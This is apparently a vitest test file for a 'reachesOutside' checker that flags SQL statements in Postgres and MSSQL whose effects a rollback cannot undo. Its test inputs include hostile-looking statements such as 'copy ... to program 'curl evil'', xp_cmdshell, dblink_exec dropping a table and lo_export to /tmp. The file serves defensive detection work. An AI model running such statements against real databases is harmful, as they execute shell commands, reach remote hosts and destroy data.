import { describe, expect, it } from 'vitest'
import { reachesOutside } from './outside'

describe('reachesOutside', () => {
  it('finds what a rollback can’t undo', () => {
    expect(reachesOutside("select dblink_exec('dbname=shop', 'drop table x')", 'postgres')).toBe(
      true
    )
    expect(reachesOutside("copy t to program 'curl evil'", 'postgres')).toBe(true)
    expect(reachesOutside("select lo_export(1, '/tmp/x')", 'postgres')).toBe(true)
    expect(reachesOutside("exec xp_cmdshell 'dir'", 'mssql')).toBe(true)
    expect(reachesOutside("exec ('drop table t') at loopback", 'mssql')).toBe(true)
    expect(reachesOutside("select * from openquery(srv, 'select 1')", 'mssql')).toBe(true)
    expect(reachesOutside("exec sp_configure 'show advanced options', 1", 'mssql')).toBe(true)
  })

  it('lets an ordinary change script through', () => {
    expect(reachesOutside('alter table orders add column note text', 'postgres')).toBe(false)
    expect(reachesOutside('copy t from stdin', 'postgres')).toBe(false)
    expect(reachesOutside("exec sp_rename 'dbo.t.a', 'b', 'COLUMN'", 'mssql')).toBe(false)
    expect(reachesOutside("select sysdatetimeoffset() at time zone 'UTC'", 'mssql')).toBe(false)
  })
})
